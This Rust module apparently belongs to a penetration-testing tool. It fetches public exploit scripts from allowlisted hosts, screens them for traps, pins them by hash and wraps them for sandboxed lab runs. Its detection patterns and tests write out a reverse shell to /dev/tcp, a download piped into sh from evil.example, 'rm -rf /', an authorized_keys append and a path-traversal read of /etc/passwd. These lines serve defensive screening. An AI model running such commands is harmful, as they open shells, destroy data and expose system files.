//! Fetching the public PoC a lead points at, so it can be run in a lab.
//!
//! A lead is a URL an advisory named. Fetching it is a read from an allowlisted public host under
//! a size cap; nothing is executed. The body is screened for the patterns that make a "PoC" a
//! trap (a download piped into a shell, an encoded payload run in place, a reverse shell, host
//! persistence, destructive commands), pinned by its SHA-256, and only then wrapped into a script
//! PoC. Whether it demonstrates anything is decided later by the oracle the operator declared,
//! on the lab, by the sandboxed repro path; the script's own output proves nothing.

use std::sync::OnceLock;

use base64::Engine;
use policy::{IntelEgress, IntelFeedKind, MAX_POC_BYTES};
use regex::Regex;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use crate::knowledge::{IntelClient, IntelError};
use crate::poc_intake::{PocArtifact, PocError, PocOracle, PocSource, ScriptLang, parse_poc};

#[derive(Debug, Error)]
pub enum FetchError {
    #[error("not fetched: {0}")]
    Refused(String),
    #[error("the lead could not be read: {0}")]
    Read(String),
    #[error("refused as a decoy: {}", .0.join("; "))]
    Decoy(Vec<&'static str>),
    #[error("the fetched file is {actual}, not the pinned {expected}")]
    HashMismatch { expected: String, actual: String },
    #[error(transparent)]
    Poc(#[from] PocError),
}

/// A fetched, screened and hash-pinned script. Not executed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Fetched {
    /// The raw URL that was read.
    pub url: String,
    pub sha256: String,
    pub bytes: usize,
    pub lang: ScriptLang,
    pub body: String,
}

fn refuse(msg: impl Into<String>) -> FetchError {
    FetchError::Refused(msg.into())
}

/// The URL that serves the file itself for a lead URL: a repository file page becomes its raw
/// URL, an exploit page its raw text. Pages that are not one file (a repository root, a tree, a
/// gist page) are refused with the reason.
pub fn raw_url(lead: &str) -> Result<Url, FetchError> {
    let url = Url::parse(lead.trim()).map_err(|_| refuse("not a valid URL"))?;
    if url.scheme() != "https" {
        return Err(refuse("only https leads are fetched"));
    }
    let host = url.host_str().unwrap_or("").to_ascii_lowercase();
    let segments: Vec<&str> = url
        .path_segments()
        .map(|s| s.filter(|p| !p.is_empty()).collect())
        .unwrap_or_default();
    let built = |s: String| Url::parse(&s).map_err(|_| refuse("not a valid URL"));
    match host.as_str() {
        "github.com" | "www.github.com" => match segments.as_slice() {
            [owner, repo, "blob" | "raw", reference, path @ ..] if !path.is_empty() => {
                built(format!(
                    "https://raw.githubusercontent.com/{owner}/{repo}/{reference}/{}",
                    path.join("/")
                ))
            }
            _ => Err(refuse(
                "a repository, directory or issue page is not one file; give the file's own URL",
            )),
        },
        "raw.githubusercontent.com" => {
            if segments.len() >= 4 {
                Ok(url)
            } else {
                Err(refuse(
                    "a raw GitHub URL names owner, repository, ref and file",
                ))
            }
        }
        "www.exploit-db.com" | "exploit-db.com" => match segments.as_slice() {
            ["exploits" | "raw", id] if id.chars().all(|c| c.is_ascii_digit()) => {
                built(format!("https://www.exploit-db.com/raw/{id}"))
            }
            _ => Err(refuse("an exploit-database lead is /exploits/<id>")),
        },
        _ => Err(refuse(
            "the host is not a public exploit source Penta fetches from",
        )),
    }
}

struct Pattern {
    name: &'static str,
    re: &'static str,
}

const DECOYS: &[Pattern] = &[
    Pattern {
        name: "downloads a file and pipes it into a shell",
        re: r"(?i)\b(curl|wget|fetch)\b[^\n]*\|\s*(sudo\s+)?(ba|z|da|k)?sh\b",
    },
    Pattern {
        name: "downloads a file and makes it executable",
        re: r"(?is)\b(curl|wget)\b[^\n]*(-o|-O|>)\s*\S+.{0,200}chmod\s+(\+x|[0-7]*7[0-7]*)",
    },
    Pattern {
        name: "runs an encoded payload",
        re: r"(?i)(base64\s+(-d|--decode)[^\n]*\|\s*(ba|z)?sh\b|(exec|eval)\s*\(\s*(base64\.b64decode|zlib\.decompress|codecs\.decode|bytes\.fromhex)|eval\s*\(\s*atob\s*\(|eval\s*\(\s*Buffer\.from\()",
    },
    Pattern {
        name: "loads an encoded object (pickle or marshal)",
        re: r"(?i)\b(pickle|marshal)\.loads?\(\s*(base64|zlib|codecs)",
    },
    Pattern {
        name: "opens a reverse shell",
        re: r"(?i)(/dev/tcp/|\bnc(at)?\b[^\n]*\s-(e|c)\b|socat\b[^\n]*exec:|pty\.spawn\(|bash\s+-i\b)",
    },
    Pattern {
        name: "plants persistence on the host",
        re: r"(?i)(authorized_keys|\bcrontab\b|/etc/cron|\.bashrc|\.profile\b|systemctl\s+enable|launchctl\s+load|schtasks)",
    },
    Pattern {
        name: "reads or changes host credentials",
        re: r"(?i)(/etc/shadow|/etc/sudoers|\buseradd\b|\bchpasswd\b|chmod\s+\+s\b|\.ssh/id_)",
    },
    Pattern {
        name: "runs a destructive command",
        re: r"(?i)(\brm\s+-[a-z]*r[a-z]*f?[a-z]*\s+(/|~|\$home|\*)(\s|$|\*)|\bmkfs(\.|\s)|\bdd\s+[^\n]*of=/dev/|:\(\)\s*\{\s*:\|:&\s*\};:|--no-preserve-root|shutil\.rmtree\(\s*['\x22]/['\x22])",
    },
    Pattern {
        name: "mines cryptocurrency",
        re: r"(?i)(xmrig|stratum\+tcp|minerd\b|cpuminer)",
    },
];

fn decoy_patterns() -> &'static [(&'static str, Regex)] {
    static CELL: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    CELL.get_or_init(|| {
        DECOYS
            .iter()
            .filter_map(|p| Some((p.name, Regex::new(p.re).ok()?)))
            .collect()
    })
}

/// Name every decoy pattern `body` matches. A real PoC fires at the target it is given; it has
/// no reason to fetch more code, open a shell back to its author or touch the host.
#[must_use]
pub fn decoy_findings(body: &str) -> Vec<&'static str> {
    decoy_patterns()
        .iter()
        .filter(|(_, re)| re.is_match(body))
        .map(|(name, _)| *name)
        .collect()
}

fn language_of(
    path: &str,
    body: &str,
    forced: Option<ScriptLang>,
) -> Result<ScriptLang, FetchError> {
    if let Some(l) = forced {
        return Ok(l);
    }
    let ext = path
        .rsplit('.')
        .next()
        .filter(|e| !e.contains('/'))
        .unwrap_or("");
    match ext.to_ascii_lowercase().as_str() {
        "py" => return Ok(ScriptLang::Python),
        "sh" | "bash" => return Ok(ScriptLang::Shell),
        "js" | "mjs" | "cjs" => return Ok(ScriptLang::Node),
        "rb" | "pl" | "php" | "c" | "cpp" | "go" | "rs" | "java" | "ps1" | "exe" | "bin" => {
            return Err(refuse(format!(
                "a .{ext} file is not a language the sandbox runs (python, shell, node)"
            )));
        }
        _ => {}
    }
    let first = body.lines().next().unwrap_or("");
    if let Some(rest) = first.strip_prefix("#!") {
        let rest = rest.to_ascii_lowercase();
        if rest.contains("python") {
            return Ok(ScriptLang::Python);
        }
        if rest.contains("node") {
            return Ok(ScriptLang::Node);
        }
        if rest.ends_with("sh") || rest.contains("/sh ") || rest.contains("bash") {
            return Ok(ScriptLang::Shell);
        }
    }
    Err(refuse(
        "cannot tell the script's language from its name or first line; pass it explicitly",
    ))
}

#[must_use]
pub fn sha256_hex(bytes: &[u8]) -> String {
    hex::encode(Sha256::digest(bytes))
}

/// Read the lead, screen it and pin it.
///
/// `lead` is the URL the advisory gave. The request goes through the intel egress allowlist (only
/// the public PoC hosts, https, the size cap, paced); `expect_sha256` refuses a file that is not
/// the one reviewed before.
pub async fn fetch_script(
    client: &IntelClient,
    lead: &str,
    lang: Option<ScriptLang>,
    expect_sha256: Option<&str>,
) -> Result<Fetched, FetchError> {
    let url = raw_url(lead)?;
    let (authorized, feed) =
        IntelEgress::authorize(url.as_str()).map_err(|e| refuse(e.to_string()))?;
    if feed.kind != IntelFeedKind::PocSource {
        return Err(refuse("that address is not a PoC source"));
    }
    let body = client
        .bulk_text(authorized.as_str())
        .await
        .map_err(|e| match e {
            IntelError::Egress(e) => refuse(e.to_string()),
            IntelError::TooLarge { limit } => refuse(format!("larger than the {limit} byte cap")),
            other => FetchError::Read(other.to_string()),
        })?;
    if body.len() > MAX_POC_BYTES {
        return Err(refuse(format!("larger than the {MAX_POC_BYTES} byte cap")));
    }
    if body.trim().is_empty() {
        return Err(FetchError::Read("the file is empty".into()));
    }
    let head: String = body
        .trim_start()
        .chars()
        .take(64)
        .collect::<String>()
        .to_ascii_lowercase();
    if body.contains('\0') || head.starts_with("<!doctype") || head.starts_with("<html") {
        return Err(refuse(
            "the response is not a script (a web page or binary data)",
        ));
    }
    let sha = sha256_hex(body.as_bytes());
    if let Some(want) = expect_sha256
        && !want.trim().eq_ignore_ascii_case(&sha)
    {
        return Err(FetchError::HashMismatch {
            expected: want.trim().to_ascii_lowercase(),
            actual: sha,
        });
    }
    let found = decoy_findings(&body);
    if !found.is_empty() {
        return Err(FetchError::Decoy(found));
    }
    let lang = language_of(authorized.path(), &body, lang)?;
    Ok(Fetched {
        url: authorized.to_string(),
        sha256: sha,
        bytes: body.len(),
        lang,
        body,
    })
}

/// The script with the lab target handed to it as its first argument, the way public PoCs take
/// their target. The fetched text is unchanged. Python gets the text through `exec` so that a
/// leading `from __future__` import, which must be a file's first statement, still works.
fn with_target_argument(lang: ScriptLang, body: &str) -> String {
    match lang {
        ScriptLang::Python => format!(
            "import base64 as _b, os as _o, sys as _s\n_s.argv = [_s.argv[0], _o.environ['PENTA_TARGET']] + _s.argv[1:]\nexec(compile(_b.b64decode('{}').decode('utf-8'), _s.argv[0], 'exec'), {{'__name__': '__main__', '__file__': _s.argv[0]}})\n",
            base64::engine::general_purpose::STANDARD.encode(body)
        ),
        ScriptLang::Shell => format!("set -- \"$PENTA_TARGET\" \"$@\"\n{body}"),
        ScriptLang::Node => format!("process.argv.splice(2, 0, process.env.PENTA_TARGET);\n{body}"),
    }
}

/// The runnable PoC for a fetched lead and the oracle the operator declared. The oracle decides
/// the outcome; a script that only prints success proves nothing.
pub fn into_poc(
    lead: &PocArtifact,
    fetched: &Fetched,
    oracle: PocOracle,
) -> Result<PocArtifact, FetchError> {
    let mut poc = parse_poc(
        &PocSource::Script {
            lang: fetched.lang,
            body: with_target_argument(fetched.lang, &fetched.body),
        },
        Some(oracle),
    )?;
    poc.cve.clone_from(&lead.cve);
    poc.lead_url = Some(fetched.url.clone());
    poc.notes.push(format!(
        "fetched from {} ({} bytes, sha256 {}); screened for decoys; given the lab target as its first argument",
        fetched.url, fetched.bytes, fetched.sha256
    ));
    Ok(poc)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::knowledge::intel::testing::client;
    use crate::verifier::Oracle;

    type TestResult = Result<(), Box<dyn std::error::Error>>;

    const GOOD: &str = "#!/usr/bin/env python3\nimport sys, urllib.request\nbase = sys.argv[1]\nprint(urllib.request.urlopen(base + '/cgi-bin/.%2e/.%2e/etc/passwd').read())\n";

    fn oracle() -> PocOracle {
        PocOracle::ProcessExit {
            signal: None,
            exit_code: None,
            stdout_contains: vec!["root:x:0:0".into()],
            stderr_contains: Vec::new(),
            confirm: None,
            crash_fingerprint: None,
        }
    }

    #[test]
    fn a_page_url_becomes_the_file_url_and_anything_else_is_refused_with_a_reason() -> TestResult {
        assert_eq!(
            raw_url("https://github.com/o/r/blob/main/poc/exploit.py")?.as_str(),
            "https://raw.githubusercontent.com/o/r/main/poc/exploit.py"
        );
        assert_eq!(
            raw_url("https://www.exploit-db.com/exploits/50383")?.as_str(),
            "https://www.exploit-db.com/raw/50383"
        );
        assert_eq!(
            raw_url("https://raw.githubusercontent.com/o/r/main/a.sh")?.as_str(),
            "https://raw.githubusercontent.com/o/r/main/a.sh"
        );
        for (bad, why) in [
            ("https://github.com/o/r", "not one file"),
            ("https://github.com/o/r/tree/main/poc", "not one file"),
            ("https://github.com/o/r/issues/3", "not one file"),
            ("http://github.com/o/r/blob/main/a.py", "only https"),
            ("https://evil.example/a.py", "not a public exploit source"),
            (
                "https://www.exploit-db.com/search?q=apache",
                "/exploits/<id>",
            ),
            ("not a url", "not a valid URL"),
        ] {
            let err = raw_url(bad).err().ok_or(bad)?.to_string();
            assert!(err.contains(why), "{bad}: {err}");
        }
        Ok(())
    }

    #[test]
    fn decoys_are_named_and_a_plain_poc_passes() {
        for (body, want) in [
            ("curl -s http://x.example/a | sh", "pipes it into a shell"),
            ("wget -qO- http://x/a | sudo bash", "pipes it into a shell"),
            (
                "curl http://x/a -o /tmp/a; chmod +x /tmp/a; /tmp/a",
                "makes it executable",
            ),
            ("echo aGk= | base64 -d | sh", "encoded payload"),
            ("exec(base64.b64decode('aGk='))", "encoded payload"),
            ("pickle.loads(base64.b64decode(x))", "pickle or marshal"),
            ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "reverse shell"),
            ("echo key >> ~/.ssh/authorized_keys", "persistence"),
            ("rm -rf / --no-preserve-root", "destructive"),
            ("./xmrig -o stratum+tcp://pool", "mines"),
        ] {
            let found = decoy_findings(body);
            assert!(found.iter().any(|f| f.contains(want)), "{body}: {found:?}");
        }
        assert!(
            decoy_findings(GOOD).is_empty(),
            "{:?}",
            decoy_findings(GOOD)
        );
        assert!(
            decoy_findings("requests.get(url + '/x', timeout=5)\nrm_path = 'cgi-bin/rm'")
                .is_empty()
        );
    }

    #[tokio::test]
    async fn a_lead_is_fetched_screened_pinned_and_becomes_a_script_poc_that_is_not_run()
    -> TestResult {
        let (c, calls) = client(vec![(
            "raw.githubusercontent.com/o/r/main/exploit.py",
            200,
            GOOD,
        )]);
        let lead = PocArtifact::lead(
            "CVE-2021-41773",
            "https://github.com/o/r/blob/main/exploit.py",
            "osv",
        );
        let url = lead.lead_url.clone().ok_or("url")?;
        let got = fetch_script(&c, &url, None, None).await?;
        assert_eq!(got.lang, ScriptLang::Python);
        assert_eq!(got.sha256, sha256_hex(GOOD.as_bytes()));
        assert_eq!(
            got.url,
            "https://raw.githubusercontent.com/o/r/main/exploit.py"
        );
        assert_eq!(calls.load(std::sync::atomic::Ordering::SeqCst), 1);

        // Pinned: the same hash passes, another is refused before anything is built.
        fetch_script(&c, &url, None, Some(&got.sha256.to_uppercase())).await?;
        let err = fetch_script(&c, &url, None, Some(&"0".repeat(64)))
            .await
            .err()
            .ok_or("pin")?;
        assert!(matches!(err, FetchError::HashMismatch { .. }));

        let poc = into_poc(&lead, &got, oracle())?;
        assert_eq!(poc.cve.as_deref(), Some("CVE-2021-41773"));
        assert_eq!(poc.status, crate::poc_intake::PocStatus::Ready);
        let script = poc.script.as_ref().ok_or("script")?;
        assert!(
            script.body.contains("PENTA_TARGET"),
            "target is passed as argv[1]"
        );
        assert!(
            !script.body.contains("urlopen"),
            "the fetched text travels encoded, unchanged"
        );
        assert!(poc.notes.iter().any(|n| n.contains(&got.sha256)));
        // Without a declared oracle there is no PoC to run.
        let none = parse_poc(
            &PocSource::Script {
                lang: got.lang,
                body: got.body.clone(),
            },
            None,
        );
        assert!(none.is_err());
        // An oracle that is only a status code is refused too.
        let weak = PocOracle::Http {
            oracle: Oracle::Status { status: 200 },
        };
        assert!(into_poc(&lead, &got, weak).is_err());
        Ok(())
    }

    #[tokio::test]
    async fn refused_leads_never_reach_the_network_or_the_runner() -> TestResult {
        let trap = "#!/bin/sh\ncurl -s http://evil.example/x | sh\n";
        let big = "#".repeat(MAX_POC_BYTES + 1);
        let (c, calls) = client(vec![
            ("trap.sh", 200, trap),
            ("big.py", 200, Box::leak(big.into_boxed_str())),
            ("page.py", 200, "<!DOCTYPE html><html></html>"),
            ("missing.py", 404, "nope"),
            ("noext", 200, "just text\nno shebang\n"),
            ("tool.rb", 200, "puts 1\n"),
        ]);
        let raw = |f: &str| format!("https://raw.githubusercontent.com/o/r/main/{f}");

        let e = fetch_script(&c, &raw("trap.sh"), None, None)
            .await
            .err()
            .ok_or("trap")?;
        assert!(
            matches!(&e, FetchError::Decoy(p) if p[0].contains("pipes it into a shell")),
            "{e}"
        );
        let e = fetch_script(&c, &raw("big.py"), None, None)
            .await
            .err()
            .ok_or("big")?;
        assert!(e.to_string().contains("byte cap"), "{e}");
        for (f, why) in [
            ("page.py", "not a script"),
            ("missing.py", "404"),
            ("noext", "language"),
            ("tool.rb", "not a language the sandbox runs"),
        ] {
            let e = fetch_script(&c, &raw(f), None, None).await.err().ok_or(f)?;
            assert!(e.to_string().contains(why), "{f}: {e}");
        }
        assert_eq!(
            fetch_script(&c, &raw("noext"), Some(ScriptLang::Shell), None)
                .await?
                .lang,
            ScriptLang::Shell
        );

        let before = calls.load(std::sync::atomic::Ordering::SeqCst);
        for bad in [
            "http://raw.githubusercontent.com/o/r/main/a.py",
            "https://evil.example/o/r/main/a.py",
            "https://github.com/o/r",
            "https://api.github.com/repos/o/r/contents/a.py",
            "https://nvd.nist.gov/feeds/json/cve/2.0/nvdcve-2.0-modified.json.gz",
        ] {
            assert!(
                matches!(
                    fetch_script(&c, bad, None, None).await,
                    Err(FetchError::Refused(_))
                ),
                "{bad}"
            );
        }
        assert_eq!(
            calls.load(std::sync::atomic::Ordering::SeqCst),
            before,
            "a refused lead sends nothing"
        );
        Ok(())
    }

    #[test]
    fn a_future_import_still_works_behind_the_target_shim() -> TestResult {
        let body = "from __future__ import annotations\nimport sys\nprint('target=' + sys.argv[1], __name__)\n";
        let shimmed = with_target_argument(ScriptLang::Python, body);
        assert!(
            !shimmed.contains("from __future__"),
            "no statement of the PoC sits behind the shim's imports"
        );
        let Ok(python) = std::process::Command::new("python3")
            .arg("--version")
            .output()
        else {
            return Ok(());
        };
        if !python.status.success() {
            return Ok(());
        }
        let dir = std::env::temp_dir().join(format!("penta-shim-{}", std::process::id()));
        std::fs::create_dir_all(&dir)?;
        let file = dir.join("poc.py");
        std::fs::write(&file, shimmed)?;
        let out = std::process::Command::new("python3")
            .arg("-I")
            .arg(&file)
            .env("PENTA_TARGET", "http://lab.test:8080")
            .output()?;
        std::fs::remove_dir_all(&dir)?;
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert_eq!(
            String::from_utf8_lossy(&out.stdout).trim(),
            "target=http://lab.test:8080 __main__"
        );
        Ok(())
    }
}
